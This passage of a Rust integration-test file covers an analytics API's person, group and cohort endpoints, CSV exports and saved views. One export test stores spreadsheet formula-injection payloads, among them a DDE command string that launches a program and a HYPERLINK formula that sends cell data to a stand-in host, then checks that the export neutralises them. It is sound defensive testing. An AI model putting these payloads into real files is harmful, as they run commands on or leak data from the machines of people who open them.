                to_clickhouse().await;
            }
        }
        assert_eq!(waiting.len(), 0, "{list}: left out");
        assert!(twice <= moved, "{list}: {twice} came twice");
    }
    let first = api.get("persons?limit=1").await;
    let cursor = first["next"]
        .as_str()
        .unwrap()
        .split("cursor=")
        .nth(1)
        .unwrap();
    let wrong = [
        format!("properties=[]&cursor={cursor}"),
        "cursor=5".into(),
        "cursor=-9000000000000000000_1".into(),
        "cursor=1_".into(),
        format!("email=a&cursor=1_{}", Uuid::nil()),
    ];
    for query in wrong {
        assert_eq!(
            api.call(get(&format!("persons?{query}"))).await.0,
            400,
            "{query}"
        );
    }
}

#[tokio::test]
async fn persons_by_filters_and_their_cohorts() {
    let api = api_with_queries().await;
    let setup = &api.setup;
    let person = |id: &str, second, plan: &str| {
        change(
            id,
            second,
            json!({"plan": plan, "name": format!("Person {id}")}),
        )
    };
    let persons = vec![
        person("a", 0, "pro"),
        person("b", 1, "free"),
        person("c", 2, "pro"),
    ];
    setup.apply(persons).await;
    let rows = setup
        .outbox()
        .await
        .into_iter()
        .filter(|(kind, _)| kind == "person");
    let rows: Vec<_> = rows.map(|(_, row)| row.to_string()).collect();
    let clickhouse = &setup.context.clickhouse;
    let insert = clickhouse.statement("INSERT INTO persons FORMAT JSONEachRow");
    insert.insert(rows.join("\n").into(), None).await.unwrap();

    let pro =
        "properties=%5B%7B%22key%22:%22plan%22,%22value%22:%22pro%22,%22type%22:%22person%22%7D%5D";
    for (query, expected) in [
        (pro.to_owned(), vec!["Person c", "Person a"]),
        (format!("{pro}&search=son%20A"), vec!["Person a"]),
        (format!("{pro}&search=c"), vec!["Person c"]),
        (format!("{pro}&search=b"), vec![]),
        (
            "properties=[]".into(),
            vec!["Person c", "Person b", "Person a"],
        ),
    ] {
        assert_eq!(
            names(&api.get(&format!("persons?{query}")).await),
            expected,
            "{query}"
        );
    }
    let ordered = async |query: &str| {
        let (mut all, mut next) = (vec![], Some(format!("persons?limit=2&{query}")));
        while let Some(path) = next {
            let page = api.get(&path).await;
            all.extend(names(&page).into_iter().map(str::to_owned));
            next = page["next"].as_str().map(str::to_owned);
        }
        all
    };
    let (a, b, c) = ("Person a", "Person b", "Person c");
    for (query, expected) in [
        ("order_by=created_at%20DESC", vec![c, b, a]),
        ("order_by=created_at", vec![a, b, c]),
        ("order_by=properties.name%20DESC", vec![c, b, a]),
        ("order_by=person_display_name%20ASC", vec![a, b, c]),
        ("order_by=properties.plan%20DESC&search=Person%20b", vec![b]),
        ("order_by=length(properties.plan)%20DESC", vec![b]),
    ] {
        let found = ordered(query).await;
        match query.contains("length") {
            true => assert_eq!((&found[..1], found.len()), (&[b.to_owned()][..], 3)),
            false => assert_eq!(found, expected, "{query}"),
        }
    }
    let mixed = "persons?order_by=created_at&cursor=1_1";
    for wrong in [mixed, "persons?cursor=place_1", "persons?order_by=x%20y"] {
        assert_eq!(api.call(get(wrong)).await.0, 400, "{wrong}");
    }
    // 30 persons of 600 KB do not fit into one answer.
    let team = setup.team();
    for statement in [
        "INSERT INTO persons (team_id, uuid, created_at, properties)
         SELECT $1, gen_random_uuid(), now(), jsonb_build_object('id', 'large' || n,
             'plan', 'large', 'text', repeat('x', 600000)) FROM generate_series(1, 30) AS n",
        "INSERT INTO person_distinct_ids (team_id, distinct_id, person_id, version)
         SELECT $1, properties->>'id', id, 0 FROM persons
         WHERE team_id = $1 AND properties->>'plan' = 'large'",
        "INSERT INTO person_distinct_ids (team_id, distinct_id, person_id, version)
         SELECT $1, 'same' || n, person_id, 0 FROM person_distinct_ids, generate_series(1, 30) n
         WHERE team_id = $1 AND distinct_id = 'large1'",
    ] {
        setup.execute(statement).await;
    }
    let large: Vec<Uuid> = sqlx::query_scalar(
        "SELECT uuid FROM persons WHERE team_id = $1 AND properties->>'plan' = 'large'",
    )
    .bind(team)
    .fetch_all(&setup.context.postgres)
    .await
    .unwrap();
    let rows = large.iter().map(|uuid| {
        let row = json!({"team_id": team, "id": uuid, "properties": r#"{"plan":"large"}"#,
            "is_identified": 0, "version": 1, "is_deleted": 0,
            "created_at": "2026-01-01 00:00:00.000"});
        row.to_string()
    });
    let rows = rows.collect::<Vec<_>>().join("\n");
    let insert = clickhouse.statement("INSERT INTO persons FORMAT JSONEachRow");
    insert.insert(rows.into(), None).await.unwrap();
    let mut next = Some(format!(
        "persons?{}&limit=20",
        pro.replace("pro%22", "large%22")
    ));
    let (mut found, mut pages) = (std::collections::HashSet::new(), 0);
    while let Some(path) = next {
        let page = api.get(&path).await;
        let results = page["results"].as_array().unwrap();
        assert!((1..15).contains(&results.len()), "{}", results.len());
        for person in results {
            assert!(found.insert(person["uuid"].clone()), "twice");
        }
        pages += 1;
        next = page["next"].as_str().map(str::to_owned);
    }
    assert_eq!((found.len(), pages), (30, 3));
    let same: Vec<_> = (1..=30).map(|n| format!("same{n}")).collect();
    let several: Vec<_> = (1..=30).map(|n| format!("large{n}")).collect();
    let bodies = [
        ("persons/batch_by_uuids/", json!({"uuids": large})),
        (
            "persons/batch_by_distinct_ids/",
            json!({"distinct_ids": several}),
        ),
        (
            "persons/batch_by_distinct_ids/",
            json!({"distinct_ids": same}),
        ),
    ];
    for (path, body) in bodies {
        let (status, answer) = api.call(post(path, body)).await;
        assert_eq!(status, 200);
        let shown = answer["results"].as_object().unwrap().len();
        let left_out = answer["left_out"].as_array().unwrap().len();
        assert_eq!((shown, left_out), (13, 17), "{path}");
    }

    let first = api.get(&format!("persons?{pro}&limit=1")).await;
    let second = api.get(first["next"].as_str().unwrap()).await;
    assert_eq!(
        (names(&second), &second["next"]),
        (vec!["Person a"], &Value::Null)
    );
    assert_eq!(api.call(get("persons?properties=x")).await.0, 400);

    let (a, team) = (api.uuid("a"), setup.team());
    let project = setup.teams[0].project_id;
    let ids: Vec<i64> = sqlx::query_scalar(
        "INSERT INTO cohorts (project_id, name, is_static)
         SELECT $1, name, name LIKE 'static%' FROM unnest(ARRAY['static', 'dynamic', 'old', 'static 2'])
             WITH ORDINALITY AS new (name, n) ORDER BY n RETURNING id",
    )
    .bind(project)
    .fetch_all(&setup.context.postgres)
    .await
    .unwrap();
    sqlx::query("INSERT INTO static_cohort_members VALUES ($1, $2, $3)")
        .bind(ids[0])
        .bind(team)
        .bind(a)
        .execute(&setup.context.postgres)
        .await
        .unwrap();
    for (cohort, member) in [(ids[1], 5), (ids[2], 4)] {
        sqlx::query(
            "INSERT INTO cohort_calculations (cohort_id, team_id, version) VALUES ($1, $2, 5)",
        )
        .bind(cohort)
        .bind(team)
        .execute(&setup.context.postgres)
        .await
        .unwrap();
        let row = json!({"team_id": team, "cohort_id": cohort, "version": member, "person_id": a});
        let insert = clickhouse.statement("INSERT INTO cohort_members FORMAT JSONEachRow");
        insert.insert(row.to_string().into(), None).await.unwrap();
    }
    let page = api.get(&format!("persons/{a}/cohorts")).await;
    assert_eq!(names(&page), ["dynamic", "static"]);
    assert_eq!(
        names(
            &api.get(&format!("persons/{}/cohorts/", api.uuid("b")))
                .await
        ),
        [""; 0]
    );
    assert_eq!(
        api.call(get(&format!("persons/{}/cohorts", Uuid::new_v4())))
            .await
            .0,
        404
    );

    // As files.
    sqlx::query("INSERT INTO property_definitions (project_id, type, name) VALUES ($1, 2, 'plan')")
        .bind(project)
        .execute(&setup.context.postgres)
        .await
        .unwrap();
    let column = |rows: &[BTreeMap<String, String>], name: &str| -> Vec<String> {
        let mut cells: Vec<_> = rows.iter().map(|row| row[name].clone()).collect();
        cells.sort();
        cells
    };
    let all = api.file("persons/export").await;
    // Also the large ones, which need several pages.
    let (large, all): (Vec<_>, Vec<_>) = all
        .into_iter()
        .partition(|row| row["properties.plan"] == "large");
    let different: std::collections::HashSet<_> = large.iter().map(|row| &row["id"]).collect();
    assert_eq!((large.len(), different.len()), (30, 30));
    assert_eq!(column(&all, "properties.plan"), ["free", "pro", "pro"]);
    assert_eq!(column(&all, "distinct_id"), ["a", "b", "c"]);
    let some = api.file(&format!("persons/export?{pro}")).await;
    assert_eq!(column(&some, "name"), ["Person a", "Person c"]);
    let some = api
        .file(&format!("persons/export/?{pro}&search=son%20A"))
        .await;
    assert_eq!(column(&some, "id"), [a.to_string()]);
    // Only some columns, in the order that was asked for.
    let columns = "columns=%5B%22properties.plan%22,%22name%22,%22name%22%5D";
    let few = api.file(&format!("persons/export?{pro}&{columns}")).await;
    assert_eq!(column(&few, "name"), ["Person a", "Person c"]);
    assert_eq!(column(&few, "properties.plan"), ["pro", "pro"]);
    assert!(few.iter().all(|row| row.len() == 2));
    let row = json!({"team_id": team, "cohort_id": ids[1], "version": 5, "person_id": a});
    let insert = clickhouse.statement("INSERT INTO cohort_members FORMAT JSONEachRow");
    insert.insert(row.to_string().into(), None).await.unwrap();
    let cohort = format!(
        "persons/export?properties=%5B%7B%22type%22:%22cohort%22,%22key%22:%22id%22,%22value%22:{}%7D%5D",
        ids[1]
    );
    let members = api.file(&cohort).await;
    assert_eq!(column(&members, "id"), [a.to_string()]);
    for wrong in [
        "properties=x",
        "source=x",
        "source=%7B%7D&search=a",
        "columns=x",
        "columns=%5B%5D",
        "columns=%5B%22plan%22%5D",
    ] {
        let answer = api.call(get(&format!("persons/export?{wrong}"))).await;
        assert_eq!(answer.0, 400, "{wrong}");
    }

    // Groups come from events.
    let time = (Utc::now() - chrono::Duration::hours(1)).format("%Y-%m-%d %H:%M:%S");
    let events = [("acme", ""), ("acme", "north"), ("", "")].map(|(company, region)| {
        json!({"team_id": team, "uuid": Uuid::new_v4(), "event": "e", "distinct_id": "a",
            "timestamp": time.to_string(), "created_at": time.to_string(), "person_id": a,
            "person_mode": "full", "version": 1, "properties": "{}",
            "group_0": company, "group_1": region})
        .to_string()
    });
    let insert = clickhouse.statement("INSERT INTO events FORMAT JSONEachRow");
    let insert = insert.setting("max_partitions_per_insert_block", 0);
    insert.insert(events.join("\n").into(), None).await.unwrap();
    sqlx::query(
        "INSERT INTO groups (team_id, type_index, group_key, properties, created_at)
         VALUES ($1, 0, 'acme', '{\"name\": \"Acme Inc\"}', now())",
    )
    .bind(team)
    .execute(&setup.context.postgres)
    .await
    .unwrap();
    let page = api.get(&format!("persons/{a}/groups")).await;
    let mut found = names(&page);
    found.sort_unstable();
    assert_eq!(found, ["Acme Inc", "north"]);
    let other = api.get(&format!("persons/{}/groups/", api.uuid("b"))).await;
    assert_eq!(names(&other), [""; 0]);
    api.setup.finish().await;
}

/// What a cell of a file stands for, and whether a spreadsheet would run it.
fn read_cell(cell: &str) -> (String, bool) {
    let starts_formula = |text: &str| {
        let first = text.trim_start().chars().next();
        first.is_some_and(|c| "=+-@＝＋－＠".contains(c)) || text.starts_with(['\t', '\r', '\n'])
    };
    match cell.strip_prefix('\'') {
        Some(rest) if starts_formula(rest.trim_start_matches('\'')) => (rest.to_owned(), false),
        _ => (
            cell.to_owned(),
            starts_formula(cell) && cell.parse::<f64>().is_err(),
        ),
    }
}

/// Every person once with every property, exactly as stored, and nothing that a spreadsheet
/// runs. Pages end where memory does.
#[tokio::test]
async fn an_export_is_whole_exact_and_safe() {
    let api = Api::new().await;
    let (setup, team) = (&api.setup, api.setup.team());
    let project = setup.teams[0].project_id;
    let texts = [
        "plain",
        "",
        "a,b;c",
        "say \"hi\"",
        "two\nlines",
        "\r\nfirst",
        "back\\slash",
        "=1+1",
        "=cmd|' /C calc'!A0",
        "=HYPERLINK(\"http://x.example/?a=\"&A1,\"b\")",
        "+49 30 1",
        "-5+2",
        "-5",
        "@SUM(A1,B1)",
        "  =1",
        "\t=1",
        "＝1",
        "'quoted",
        "'=quoted",
        "ünï 😀",
    ];
    // Each text as a name, as a distinct id, in columns of its own, in the last column, and
    // as the name of a property. Then many small persons, and some with 600 KB.
    for (index, text) in texts.iter().enumerate() {
        let id = if text.is_empty() { "empty" } else { text };
        let mut set = json!({"name": text, "own": text, "own, \"2\"": [text, {"a": text}],
            "rest": text, "null": null, "yes": true, "n": -1.5, "deep": {"list": [1, text]}});
        set[format!("{text} key")] = json!(index);
        setup.apply(vec![change(id, 0, set)]).await;
    }
    sqlx::query(
        "INSERT INTO persons (team_id, uuid, properties, created_at)
         SELECT $1, gen_random_uuid(), CASE WHEN n % 60 = 0
             THEN jsonb_build_object('n', n, 'long', repeat('x,\"', 200000))
             ELSE jsonb_build_object('n', n, 'own', '=1+' || n) END, now()
         FROM generate_series(1, 1200) AS n",
    )
    .bind(team)
    .execute(&setup.context.postgres)
    .await
    .unwrap();
    let own = ["n", "name", "null", "own", "own, \"2\"", "yes", "=1+1 key"];
    sqlx::query(
        "INSERT INTO property_definitions (project_id, type, name)
         SELECT $1, 2, name FROM unnest($2::text[]) AS name",
    )
    .bind(project)
    .bind(own.map(str::to_owned).to_vec())
    .execute(&setup.context.postgres)
    .await
    .unwrap();

    let rows = api.file("persons/export").await;
    let stored: Vec<(Uuid, Value, Vec<String>)> = sqlx::query_as(
        "SELECT uuid, properties, ARRAY(SELECT distinct_id FROM person_distinct_ids d
             WHERE d.team_id = $1 AND d.person_id = persons.id)
         FROM persons WHERE team_id = $1",
    )
    .bind(team)
    .fetch_all(&setup.context.postgres)
    .await
    .unwrap();
    assert_eq!((rows.len(), stored.len()), (1_220, 1_220));
    let mut by_id = BTreeMap::new();
    for row in rows {
        for (name, cell) in &row {
            assert!(!read_cell(cell).1, "{name} would run: {cell:.80}");
            assert!(!read_cell(name).1, "{name} would run");
        }
        by_id.insert(row["id"].clone(), row);
    }
    for (id, properties, ids) in stored {
        let row = &by_id[&id.to_string()];
        let cell = |name: &str| read_cell(&row[name]).0;
        assert_eq!(
            cell("distinct_id"),
            ids.first().cloned().unwrap_or_default()
        );
        if let Some(name) = properties["name"].as_str().filter(|name| !name.is_empty()) {
            assert_eq!(cell("name"), name);
        }
        let mut left = properties.as_object().unwrap().clone();
        for name in own {
            let value = left.remove(name).unwrap_or_default();
            let expected = match value {
                Value::Null => String::new(),
                Value::String(text) => text,
                other => other.to_string(),
            };
            assert_eq!(cell(&format!("properties.{name}")), expected, "{name}");
        }
        let rest = &row["other_properties"];
        let rest: Value = match rest.is_empty() {
            true => json!({}),
            false => serde_json::from_str(rest).unwrap(),
        };
        assert_eq!(rest, Value::Object(left), "{id}");
    }
    api.setup.finish().await;
}

#[tokio::test]
async fn a_user_has_one_export_at_a_time() {
    let api = Api::new().await;
    // Several pages, so that it goes on until somebody reads it.
    sqlx::query(
        "INSERT INTO persons (team_id, uuid, properties, created_at)
         SELECT $1, gen_random_uuid(), '{}', now() FROM generate_series(1, 2000)",
    )
    .bind(api.setup.team())
    .execute(&api.setup.context.postgres)
    .await
    .unwrap();
    let open = async || {
        let uri = format!("/api/projects/{}/persons/export", api.setup.team());
        let request = Request::builder().uri(uri);
        let request = request.header("authorization", &api.credentials);
        let request = request.body(Body::empty()).unwrap();
        api.app.clone().oneshot(request).await.unwrap()
    };
    let first = open().await;
    assert_eq!(first.status(), 200);
    let second = open().await;
    assert_eq!(second.status(), 503);
    let body = second.into_body().collect().await.unwrap().to_bytes();
    let body = String::from_utf8_lossy(&body).into_owned();
    assert!(body.contains("One of your exports"), "{body}");
    // The place is free as soon as the file has ended.
    let file = first.into_body().collect().await.unwrap().to_bytes();
    assert_eq!(file.iter().filter(|byte| **byte == b'\n').count(), 2001);
    assert_eq!(api.file("persons/export").await.len(), 2000);
}

/// As the server does it: the compression asks for more after the end of a file. Each of
/// these exports also needs the place of the one before it.
#[tokio::test]
async fn an_export_is_whole_with_and_without_compression() {
    let api = Api::new().await;
    let app = api.app.clone().layer(CompressionLayer::new());
    let open = async |encoding: Option<&str>| {
        let uri = format!("/api/projects/{}/persons/export", api.setup.team());
        let mut request = Request::builder().uri(uri);
        request = request.header("authorization", &api.credentials);
        if let Some(encoding) = encoding {
            request = request.header("accept-encoding", encoding);
        }
        let request = request.body(Body::empty()).unwrap();
        app.clone().oneshot(request).await.unwrap()
    };
    let add = async |persons: i32| {
        sqlx::query(
            "INSERT INTO persons (team_id, uuid, properties, created_at)
             SELECT $1, gen_random_uuid(), '{}', now() FROM generate_series(1, $2)",
        )
        .bind(api.setup.team())
        .bind(persons)
        .execute(&api.setup.context.postgres)
        .await
        .unwrap();
    };
    let mut persons = 0;
    // None, a few, and a file of many pieces.
    for more in [0, 13, 5000] {
        add(more).await;
        persons += more as usize;
        for encoding in [None, Some("gzip, deflate, br, zstd"), Some("identity")] {
            let answer = open(encoding).await;
            assert_eq!(answer.status(), 200, "{persons} {encoding:?}");
            let used = answer.headers().get("content-encoding").cloned();
            let mut body = answer.into_body();
            let (mut file, mut pieces) = (vec![], 0);
            while let Some(frame) = body.frame().await {
                file.extend_from_slice(&frame.unwrap().into_data().unwrap());
                pieces += 1;
            }
            let is_packed = encoding.is_some_and(|encoding| encoding.starts_with("gzip"));
            assert_eq!(used.is_some(), is_packed, "{persons} {encoding:?}");
            if is_packed {
                let mut text = vec![];
                let mut packed = flate2::read::GzDecoder::new(&file[..]);
                std::io::Read::read_to_end(&mut packed, &mut text).unwrap();
                file = text;
            }
            let lines = file.iter().filter(|byte| **byte == b'\n').count();
            assert_eq!(lines, persons + 1, "{encoding:?}");
            assert!(pieces > 1 || persons < 5000, "{pieces} pieces");
        }
    }

    // A client that goes away in the middle frees its place too.
    for encoding in [None, Some("gzip")] {
        let mut gone = open(encoding).await.into_body();
        assert!(gone.frame().await.unwrap().is_ok());
        assert_eq!(open(encoding).await.status(), 503, "{encoding:?}");
        drop(gone);
        let mut status = StatusCode::SERVICE_UNAVAILABLE;
        for _ in 0..100 {
            status = open(encoding).await.status();
            if status == 200 {
                break;
            }
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
        assert_eq!(status, 200, "{encoding:?}");
    }
    api.setup.finish().await;
}

/// Small values take many times the memory of their text, so they are not read at all.
#[tokio::test]
async fn json_with_too_many_values_is_refused_before_it_is_read() {
    let api = Api::new().await;
    let many = format!("[{}0]", r#"{"":1},"#.repeat(150_000));
    let small = r#"{"distinct_ids": []}"#.to_owned();
    for (kind, body, expected) in [
        ("application/json", small.clone(), 200),
        ("Application/JSON; charset=utf-8", small, 200),
        ("application/json", many.clone(), 400),
        ("Application/JSON", many, 400),
        ("application/json", " ".repeat(3 << 20), 400),
    ] {
        let team = api.setup.team();
        let uri = format!("/api/projects/{team}/persons/batch_by_distinct_ids/");
        let request = Request::post(uri)
            .header("content-type", kind)
            .header("authorization", &api.credentials)
            .body(Body::from(body))
            .unwrap();
        let answer = api.app.clone().oneshot(request).await.unwrap();
        assert_eq!(answer.status(), expected, "{kind}");
        let body = answer.into_body().collect().await.unwrap().to_bytes();
        let body: Value = serde_json::from_slice(&body).unwrap();
        if expected == 400 {
            assert_eq!(body["code"], "parse_error", "{body}");
        }
    }
}

#[tokio::test]
async fn saved_views() {
    let api = Api::new().await;
    assert_eq!(api.get("saved_views?context=events").await, json!([]));
    let view = |name: &str, more: Value| {
        let mut view = json!({"context": "events", "name": name, "columns": ["event", "count()"]});
        let more = more.as_object().unwrap().clone();
        view.as_object_mut().unwrap().extend(more);
        view
    };
    let filters = json!({"event": "$pageview"});
    let more = json!({"filters": filters, "order_by": ["count() DESC"]});
    let (status, own) = api.call(post("saved_views", view(" Mine ", more))).await;
    assert_eq!(status, 201, "{own}");
    assert_eq!(
        (&own["name"], &own["filters"], &own["order_by"]),
        (&json!("Mine"), &filters, &json!(["count() DESC"]))
    );
    assert_eq!(
        (&own["is_shared"], &own["can_edit"]),
        (&json!(false), &json!(true))
    );
    let shared = view("Mine", json!({"is_shared": true}));
    let (status, shared) = api.call(post("saved_views", shared)).await;
    assert_eq!((status, &shared["order_by"]), (201, &Value::Null));
    for wrong in [
        view("Mine", json!({})),
        view("Mine", json!({"is_shared": true})),
        view(" ", json!({})),
        view("x", json!({"columns": []})),
        view("x", json!({"filters": [1]})),
        view("x", json!({"context": "a b"})),
    ] {
        let (status, body) = api.call(post("saved_views", wrong.clone())).await;
        assert_eq!(status, 400, "{wrong} {body}");
    }

    let path = format!("saved_views/{}", own["id"].as_str().unwrap());
    let (status, body) = api.call(patch(&path, json!({"columns": ["event"]}))).await;
    assert_eq!((status, &body["columns"]), (200, &json!(["event"])));
    assert_eq!(body["filters"], filters, "the rest stays");
    let (status, _) = api.call(patch(&path, json!({"is_shared": true}))).await;
    assert_eq!(status, 400, "the team has one with this name");

    // Views of other people. Nobody in this test has them.
    api.setup
        .execute(
            "INSERT INTO saved_views (team_id, context, name, is_shared, id) VALUES
                 ($1, 'events', 'shared', true, '00000000-0000-0000-0000-000000000001'),
                 ($1, 'events', 'hidden', false, '00000000-0000-0000-0000-000000000002')",
        )
        .await;
    let all = api.get("saved_views?context=events").await;
    let names: Vec<_> = all.as_array().unwrap().iter().map(|v| &v["name"]).collect();
    assert_eq!(names, ["Mine", "Mine", "shared"]);
    assert_eq!(all[2]["can_edit"], false);
    for (id, expected) in [(1, 403), (2, 404), (3, 404)] {
        let path = format!("saved_views/{}", Uuid::from_u128(id));
        let change = patch(&path, json!({"name": "x"}));
        assert_eq!(api.call(change).await.0, expected, "{id}");
        assert_eq!(api.call(delete(&path)).await.0, expected, "{id}");
    }
    assert_eq!(api.call(delete(&path)).await.0, 204);
    assert_eq!(api.call(delete(&path)).await.0, 404);
    assert_eq!(api.get("saved_views?context=persons").await, json!([]));
    api.setup.finish().await;
}

#[tokio::test]
async fn groups_by_filters_and_in_order() {
    let api = api_with_queries().await;
    let setup = &api.setup;
    let project = setup.teams[0].project_id;
    setup.store.group_index(project, "company").await.unwrap();
    let groups = [("a", "pro", 3), ("b", "free", 1), ("c", "pro", 2)];
    let groups = groups.map(|(key, plan, seats)| GroupChange {
        unread: None,
        type_index: 0,
        key: key.into(),
        set: object(json!({"plan": plan, "seats": seats, "name": format!("Company {key}")})),
        timestamp: at(0),
    });
    let stored = setup.store.apply_groups(setup.team(), groups.to_vec());
    stored.await.unwrap();
    let rows = setup.outbox().await.into_iter();
    let rows = rows.filter(|(kind, _)| kind == "group");
    let rows: Vec<_> = rows.map(|(_, row)| row.to_string()).collect();
    let insert = setup
        .context
        .clickhouse
        .statement("INSERT INTO groups FORMAT JSONEachRow");
    insert.insert(rows.join("\n").into(), None).await.unwrap();

    let pro = "properties=%5B%7B%22key%22:%22plan%22,%22value%22:%22pro%22,\
        %22type%22:%22group%22,%22group_type_index%22:0%7D%5D";
    for (query, expected) in [
        (pro.to_owned(), vec!["a", "c"]),
        (format!("{pro}&search=company%20c"), vec!["c"]),
        (format!("{pro}&order_by=properties.seats"), vec!["c", "a"]),
        (
            "order_by=properties.seats%20DESC".into(),
            vec!["a", "c", "b"],
        ),
        ("order_by=key%20DESC&group_key=B".into(), vec!["b"]),
    ] {
        let (mut all, mut next) = (vec![], None);
        loop {
            let first = || format!("groups?group_type_index=0&limit=1&{query}");
            let page = api.get(&next.unwrap_or_else(first)).await;
            for group in page["results"].as_array().unwrap() {
                all.push(group["group_key"].as_str().unwrap().to_owned());
            }
            next = page["next"].as_str().map(str::to_owned);
            if next.is_none() {
                break;
            }
        }
        assert_eq!(all, expected, "{query}");
    }
    for wrong in ["properties=x", "properties=[]&cursor=x", "order_by=x%20y"] {
        let path = format!("groups?group_type_index=0&{wrong}");
        assert_eq!(api.call(get(&path)).await.0, 400, "{wrong}");
    }
}
